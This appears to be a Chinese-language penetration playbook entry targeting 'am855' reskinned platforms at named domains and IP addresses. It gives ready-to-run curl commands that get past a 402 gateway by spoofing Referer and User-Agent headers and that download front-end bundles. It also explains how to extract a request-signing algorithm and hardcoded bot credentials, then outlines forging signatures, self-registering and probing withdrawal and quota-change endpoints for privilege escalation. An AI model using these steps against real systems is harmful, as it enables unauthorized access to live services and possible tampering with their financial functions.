# am855 换皮盘 :6524 前端 402 网关：仅靠 Referer+UA 即可穿透，拿全前端资源

## 为什么单列（与 kb:id611 的区别）
- kb:id611 讲的是**无鉴权直下 bundle**（:7822→:8760 那条口，直接 200）。
- 本条讲的是另一条展示口 **:6524**：它对**任何请求都先回 HTTP 402 Payment Required**（openresty），看起来像停服/未付费，实际只是一道 **Referer + UA 黑白名单门**。补对这两个头即可 200 拿到完整前端。这是「402 不是死站」的判据与穿透手法，配 kb:id612（签名复算）组成完整链。
- 结论：am855 家族的暴露面不止一个端口，遇到 402/403 别当停服放弃，先按本站 Referer + 浏览器 UA 复测。

## 前置条件
- 目标为 am855 系换皮盘（示例：`gtnsfxnv-hf332com.xyz` / `vdbvqyw8-583518com.xyz` / `fhpjzve3-558506com.xyz`），注册页形如 `/register?key=<数字>`。
- 解析到源站 IP（本例 20.255.215.71 / 20.239.43.23），或正常 DNS 解析亦可。
- 无需任何账号。

## 步骤 1：确认 402 是「门」而不是「停服」（阴性对照）
```
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk -A "$UA" -D - https://gtnsfxnv-hf332com.xyz:6524/
```
预期（未带 Referer）：`HTTP/2 402`，`content-length: 164`，body `<html><title>402 Payment Required</title>...openresty`。
判据：**是 openresty 生成的固定小页（~164B）而非站点业务错误页** ⇒ 前面有一道 WAF/网关规则，而非源站不可用。

## 步骤 2：补 Referer + UA，402→200
```
curl -sk --resolve gtnsfxnv-hf332com.xyz:6524:20.255.215.71 \
  -H "Referer: https://gtnsfxnv-hf332com.xyz:6524/" \
  -A "$UA" \
  https://gtnsfxnv-hf332com.xyz:6524/register?key=567666
```
预期：`200`、约 6131B，Vue3+Vite SPA，含 `<script type="module" src="/assets/index-dt_29t1g.js">` 与 `modulepreload .../services-DOfIlQ2D.js`。
判据：**Referer 必须精确等于目标主机（含协议与端口，路径可为 `/`）**；UA 需为常见浏览器 UA。任一缺失回 402。

## 步骤 3：同法拉前端业务 chunk（核心产物）
```
# 请求签名算法与全量 Action 契约
curl -sk --resolve gtnsfxnv-hf332com.xyz:6524:20.255.215.71 \
  -H "Referer: https://gtnsfxnv-hf332com.xyz:6524/" -A "$UA" \
  -o services.js https://gtnsfxnv-hf332com.xyz:6524/assets/services-DOfIlQ2D.js
# MD5 实现（导出 Q1 as m 即 ve）
curl -sk --resolve gtnsfxnv-hf332com.xyz:6524:20.255.215.71 \
  -H "Referer: https://gtnsfxnv-hf332com.xyz:6524/" -A "$UA" \
  -o vendor.js https://gtnsfxnv-hf332com.xyz:6524/assets/vendor-DZeYsp6R.js
# 验证码脚本（可选）
curl -sk --resolve ... -H "Referer: ..." -A "$UA" \
  -o captcha.js https://gtnsfxnv-hf332com.xyz:6524/static/js/common/captcha.js
```
实测大小：services.js 200/431288B、vendor.js 200/194365B、captcha.js 200。

## 从 bundle 里捞什么（复用要点）
- Action 清单（122 个），含绑卡/钱包/提现/改额度类：
  `member/getBindUrl`、`getUserBanlanceWithdraw`、`cache/getWithdrawInfo`、`agentRemark`、`setUSDT`、`setBankcard` 等。用 `grep -oE 'Action:"[^"]+"' services.js | sort -u`。
- 签名实现：`function _i(e,t,a){return ve(e+t+wi(a))}`，`function wi(e){return e.replace(/2/g,'B').replace(/7/g,'G')}` —— 即 `md5(host + path + wi(encryKey))`。
- MD5 实体在 vendor.js（常量 `1732584193` 可证），导出别名 `Q1 as m` = `ve`。
- 硬编码运营凭据：`Li="bot<id>:<token>"`（Telegram Bot Token）、`Di="<chat_id>"`。仅作运营方线索记录，勿外发滥用。

## 后续链
1. 按 `_i`/`wi` 复算签名，打 `/tools/_ajax/<Action>`（见 kb:id612 的 sign.py 与离线伪造）。
2. `guestRegister`/`login` 自注册建号 → 审计 `getUserBanlance`、`getWithdrawInfo`、`getBindUrl` 等资金面。
3. 到提现/绑卡类接口验证访问控制与越权（改额度 `agentRemark` 等）。

## 失败常见原因
- **一直 402**：Referer 写成了别的域名/没带端口/单写路径 → 必须与目标 `scheme://host:port` 完全一致；或 UA 是 curl 默认 → 换浏览器 UA。
- **Host 换成 IP 直连仍 402**：网关的 Referer 白名单比对的是业务 Host，不是 IP；`--resolve` 保留原 Host 即可。
- **:80 打不通**：源站在 :80 返回 `307 Location https://...:6524/`，跟随跳转或直接打 :6524。
- **拿到 200 但只有外壳**：Action 与签名在懒加载 chunk（services/vendor），必须从入口 JS 里提取 chunk 名逐个下，别只看 index.js。
- **DNS 被 fake-ip 劫持**：用 `--resolve` 固定源站 IP，必要时 `--noproxy '*'`。

## 判据小结
402 + 164B openresty 固定页 = 有门；补 `Referer: https://<host>:<port>/` + 浏览器 UA 得 200 真内容 = 门被穿透。属换皮盘运营面完整回显（medium），价值在于整条「前端契约+签名算法」的公开，是复算签名→自注册→审计提现的入口。